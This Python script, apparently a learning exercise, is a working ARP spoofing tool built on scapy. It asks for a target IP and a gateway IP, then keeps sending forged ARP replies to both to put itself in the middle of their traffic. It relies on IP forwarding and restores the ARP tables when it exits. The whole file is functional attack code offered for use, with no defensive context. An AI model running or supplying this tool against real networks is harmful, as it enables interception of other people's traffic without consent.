#!/usr/bin/env python

# setup forwarding
# run this command
    # echo 1> /proc/sys/net/ipv4/ip_forward

import scapy.all as scapy
import time #for time.sleep
from tabnanny import verbose


def get_mac(ip): #copy of scan function from network scanner.
    arp_request = scapy.ARP(pdst=ip) #does the arp request for the ip passed to it.
    broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff") #creates ethernet object sets dest to MAC
    arp_request_broadcast = broadcast/arp_request
    answered_list = scapy.srp(arp_request_broadcast, timeout=1, verbose=False)[0] #for first value in list

    return answered_list[0][1].hwsrc #we are only interested in the first element in the list

def spoof(target_ip, spoof_ip):
    target_mac = get_mac(target_ip)
    #op=ARP respons, pdst = destination IP, hwdst = target MAC, psrc = router IP
    packet = scapy.ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip)
    scapy.send(packet, verbose=False) #won't show the send packets on the CLI

def restore(dest_ip, src_ip):
    dest_mac = get_mac(dest_ip)
    src_mac = get_mac(src_ip)
    packet = scapy.ARP(op=2, pdst=dest_ip, hwdst=dest_mac, psrc=src_ip, hwsrc=src_mac) #unlike in spoof, we need to set src mac
    scapy.send(packet, count=4, verbose=False) #to send the packet 4 times just to be sure

target_ip = input("Enter target IP: ")
gateway_ip = input ("Enter gateway IP (hint: user route backslash n): ")
sent_packets_count = 0
try:
    while True:
        spoof(target_ip, gateway_ip)
        spoof(gateway_ip, target_ip)
        sent_packets_count = sent_packets_count + 2
        #end is set to blank so that nothing gets added to the end of the print statement
        print("\r[+] Packets sent: " + str(sent_packets_count), end="") #\r just updates the same line
        time.sleep(2) #sleeps 2 seconds
except KeyboardInterrupt:
    print ("[+] Detected CTRL + C, Program stopped. \n resetting ARP tables....Please wait.\n")
    restore(target_ip, gateway_ip)
    restore(gateway_ip, target_ip)